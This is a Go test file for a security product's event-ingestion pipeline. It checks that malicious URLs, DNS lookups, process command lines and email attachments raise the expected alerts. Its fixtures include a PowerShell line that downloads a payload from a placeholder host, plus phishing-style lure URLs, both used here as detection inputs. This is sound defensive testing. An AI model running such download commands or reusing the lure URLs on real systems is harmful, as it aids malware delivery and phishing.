package ingest

import (
	"context"
	"io"
	"net/http"
	"strings"
	"testing"
	"time"

	"sentinel/pkg/common"
	pb "sentinel/pkg/common"
	"sentinel/pkg/server/detection"
	"sentinel/pkg/server/enrichment"
	"sentinel/pkg/server/pipeline"
)

type ingestRoundTripper func(*http.Request) (*http.Response, error)

func (f ingestRoundTripper) RoundTrip(r *http.Request) (*http.Response, error) {
	return f(r)
}

type stubIngestHashMatcher struct {
	hashes map[string]enrichment.IOC
}

func (s *stubIngestHashMatcher) MatchFileHash(h string) (enrichment.IOC, bool) {
	ioc, ok := s.hashes[strings.ToLower(strings.TrimSpace(h))]
	return ioc, ok
}

func newWebEmailIngestStack(t *testing.T) (*Service, *detection.MasterEngine) {
	t.Helper()
	hc := &http.Client{
		Transport: ingestRoundTripper(func(r *http.Request) (*http.Response, error) {
			var body string
			switch {
			case strings.Contains(r.URL.String(), "urlhaus"):
				body = "https://urlhaus-drop.example/payload.exe\nhttps://drive.google.com/uc?id=evil\n"
			case strings.Contains(r.URL.String(), "openphish"):
				body = "https://openphish-login.example/signin\n"
			}
			return &http.Response{
				StatusCode: http.StatusOK,
				Body:       io.NopCloser(strings.NewReader(body)),
				Header:     make(http.Header),
			}, nil
		}),
	}

	urlFeeds := enrichment.NewURLFeedManager(enrichment.URLFeedConfig{
		Enabled:          true,
		URLhausEnabled:   true,
		URLhausURL:       "https://mock.urlhaus/feed",
		OpenPhishEnabled: true,
		OpenPhishURL:     "https://mock.openphish/feed",
		DataDir:          t.TempDir(),
	}, hc)
	if err := urlFeeds.RefreshAll(context.Background()); err != nil {
		t.Fatalf("urlFeeds.RefreshAll: %v", err)
	}

	eng := detection.NewMasterEngine()
	eng.SetURLMatcher(urlFeeds)
	eng.SetFileIOCMatcher(&stubIngestHashMatcher{
		hashes: map[string]enrichment.IOC{
			strings.Repeat("d", 64): {IOCID: "tf-mail-1", IndicatorType: "file", IndicatorValue: strings.Repeat("d", 64)},
		},
	})

	svc, err := New(pipeline.NewPipeline(pipeline.DefaultConfig()), eng, &fakePublisher{}, &fakeSink{}, Options{
		AgentOS: func(string) string { return "windows" },
	})
	if err != nil {
		t.Fatalf("ingest.New: %v", err)
	}
	return svc, eng
}

func TestE2E_MaliciousURLAndDNSIngestion(t *testing.T) {
	svc, _ := newWebEmailIngestStack(t)
	now := time.Now().Unix()

	// 1. DNS query to OpenPhish domain -> url_intel/openphish, no InvalidIP warning
	resDNS := svc.Process(context.Background(), &pb.Event{
		EventId:   "e2e-dns-1",
		HostId:    "host-web-1",
		EventType: pb.EventType_EVENT_TYPE_NETWORK,
		Timestamp: now,
		EventData: &pb.Event_Network{Network: &pb.NetworkEvent{
			Protocol:      "dns",
			RemoteAddress: "sub.openphish-login.example",
			ProcessName:   "chrome.exe",
			Pid:           1001,
		}},
	})
	if !resDNS.Alerted() || resDNS.Alerts[0].RuleID != "url_intel/openphish" {
		t.Fatalf("expected url_intel/openphish alert, got %+v", resDNS.Alerts)
	}

	// 2. HTTPS URL event -> url_intel/urlhaus, no InvalidIP warning
	resURL := svc.Process(context.Background(), &pb.Event{
		EventId:   "e2e-url-1",
		HostId:    "host-web-1",
		EventType: pb.EventType_EVENT_TYPE_NETWORK,
		Timestamp: now,
		EventData: &pb.Event_Network{Network: &pb.NetworkEvent{
			Protocol:      "https",
			RemoteAddress: "https://urlhaus-drop.example/payload.exe",
			ProcessName:   "msedge.exe",
			Pid:           1002,
		}},
	})
	if !resURL.Alerted() || resURL.Alerts[0].RuleID != "url_intel/urlhaus" || resURL.Alerts[0].Severity != "critical" {
		t.Fatalf("expected critical url_intel/urlhaus alert, got %+v", resURL.Alerts)
	}
	if svc.Stats().InvalidIP != 0 {
		t.Fatalf("expected 0 InvalidIP warnings for dns/https URL events, got %d", svc.Stats().InvalidIP)
	}

	// 3. Process command line containing URLhaus URL
	resProc := svc.Process(context.Background(), &pb.Event{
		EventId:   "e2e-proc-url-1",
		HostId:    "host-web-1",
		EventType: pb.EventType_EVENT_TYPE_PROCESS,
		Timestamp: now,
		EventData: &pb.Event_Process{Process: &pb.ProcessEvent{
			Pid:         1003,
			Name:        "powershell.exe",
			CommandLine: "powershell -c iwr https://urlhaus-drop.example/payload.exe",
		}},
	})
	if !resProc.Alerted() || resProc.Alerts[0].RuleID != "url_intel/urlhaus" {
		t.Fatalf("expected url_intel/urlhaus from process cmdline, got %+v", resProc.Alerts)
	}

	// 4. Agent url: telemetry payload (heuristic hit)
	uEnc, _ := common.EncodeURLPayload(common.URLTelemetryPayload{
		URL:         "https://user:pass@paypal.verify.evil.tk/factura.pdf.exe",
		Domain:      "paypal.verify.evil.tk",
		PID:         1004,
		ProcessName: "curl.exe",
		Timestamp:   now,
	})
	resAgentURL := svc.Process(context.Background(), &pb.Event{
		EventId:   "e2e-agent-url-1",
		HostId:    "host-web-1",
		EventType: pb.EventType_EVENT_TYPE_HASH,
		Timestamp: now,
		EventData: &pb.Event_Hash{Hash: &pb.HashEvent{
			FilePath:    "https://user:pass@paypal.verify.evil.tk/factura.pdf.exe",
			ProcessName: uEnc,
			Pid:         1004,
		}},
	})
	if !resAgentURL.Alerted() || resAgentURL.Alerts[0].DetectionMethod != "url_heuristic" {
		t.Fatalf("expected url_heuristic alert, got %+v", resAgentURL.Alerts)
	}

	// 5. Benign DNS & safe shared-host URL produce zero URL alerts
	resBenignDNS := svc.Process(context.Background(), &pb.Event{
		EventId:   "e2e-dns-safe",
		HostId:    "host-web-1",
		EventType: pb.EventType_EVENT_TYPE_NETWORK,
		Timestamp: now,
		EventData: &pb.Event_Network{Network: &pb.NetworkEvent{
			Protocol:      "dns",
			RemoteAddress: "microsoft.com",
		}},
	})
	if resBenignDNS.Alerted() {
		t.Fatalf("benign DNS must not alert, got %+v", resBenignDNS.Alerts)
	}
	resSafeDrive := svc.Process(context.Background(), &pb.Event{
		EventId:   "e2e-url-safe",
		HostId:    "host-web-1",
		EventType: pb.EventType_EVENT_TYPE_NETWORK,
		Timestamp: now,
		EventData: &pb.Event_Network{Network: &pb.NetworkEvent{
			Protocol:      "https",
			RemoteAddress: "https://drive.google.com/drive/my-drive",
		}},
	})
	if resSafeDrive.Alerted() {
		t.Fatalf("safe shared-host URL must not alert, got %+v", resSafeDrive.Alerts)
	}
}

func TestE2E_MaliciousEmailIngestionAndEnrichment(t *testing.T) {
	svc, _ := newWebEmailIngestStack(t)
	now := time.Now().Unix()

	// 1. Clean local email containing URLhaus link -> server enriches and blocks
	encURLMail, _ := common.EncodeEmailPayload(common.EmailAnalysisResult{
		From:          "external@sender.example",
		Subject:       "Revisión de documento",
		ExtractedURLs: []string{"https://urlhaus-drop.example/payload.exe"},
		RiskScore:     0,
		Timestamp:     now,
	})
	res1 := svc.Process(context.Background(), &pb.Event{
		EventId:   "e2e-mail-url-1",
		HostId:    "host-mail-1",
		EventType: pb.EventType_EVENT_TYPE_HASH,
		Timestamp: now,
		EventData: &pb.Event_Hash{Hash: &pb.HashEvent{
			FilePath:    `C:\Users\bob\Downloads\msg.eml`,
			ProcessName: encURLMail,
		}},
	})
	if !res1.Alerted() || res1.Alerts[0].RuleID != "email/phishing_url" || res1.Alerts[0].Score < 75 {
		t.Fatalf("expected email/phishing_url alert >=75, got %+v", res1.Alerts)
	}

	// 2. Email with ZIP inner hash matching ThreatFox IOC -> critical email/malicious_attachment
	encHashMail, _ := common.EncodeEmailPayload(common.EmailAnalysisResult{
		From:    "partner@example.org",
		Subject: "Archive",
		Attachments: []common.AttachmentFinding{
			{
				Filename:    "docs.zip",
				SHA256:      strings.Repeat("a", 64),
				InnerHashes: []string{strings.Repeat("d", 64)},
			},
		},
		Timestamp: now,
	})
	res2 := svc.Process(context.Background(), &pb.Event{
		EventId:   "e2e-mail-hash-1",
		HostId:    "host-mail-1",
		EventType: pb.EventType_EVENT_TYPE_HASH,
		Timestamp: now,
		EventData: &pb.Event_Hash{Hash: &pb.HashEvent{
			FilePath:    `C:\Users\bob\Downloads\archive.eml`,
			ProcessName: encHashMail,
		}},
	})
	if !res2.Alerted() || res2.Alerts[0].RuleID != "email/malicious_attachment" || res2.Alerts[0].Severity != "critical" {
		t.Fatalf("expected critical email/malicious_attachment alert, got %+v", res2.Alerts)
	}

	// 3. Email with PE disguised as PDF -> critical alert with attachment forensics
	encMismatchMail, _ := common.EncodeEmailPayload(common.EmailAnalysisResult{
		From:    "spoof@evil.tk",
		Subject: "Factura",
		Attachments: []common.AttachmentFinding{
			{
				Filename:          "factura.pdf",
				ExpectedType:      "pdf",
				DetectedType:      "pe_executable",
				MagicHex:          "4D5A9000",
				Entropy:           7.6,
				HeaderMismatch:    true,
				DangerousMismatch: true,
				RiskScore:         95,
				SHA256:            strings.Repeat("e", 64),
			},
		},
		RiskScore: 95,
		Severity:  "critical",
		Verdict:   "block",
		Timestamp: now,
	})
	res3 := svc.Process(context.Background(), &pb.Event{
		EventId:   "e2e-mail-mismatch-1",
		HostId:    "host-mail-1",
		EventType: pb.EventType_EVENT_TYPE_HASH,
		Timestamp: now,
		EventData: &pb.Event_Hash{Hash: &pb.HashEvent{
			FilePath:    `C:\Users\bob\Downloads\factura.eml`,
			ProcessName: encMismatchMail,
		}},
	})
	if !res3.Alerted() || res3.Alerts[0].Severity != "critical" {
		t.Fatalf("expected critical alert, got %+v", res3.Alerts)
	}
	if _, hasAtts := res3.Alerts[0].EventData["attachments"]; !hasAtts {
		t.Fatal("expected attachments forensics in alert EventData")
	}
}
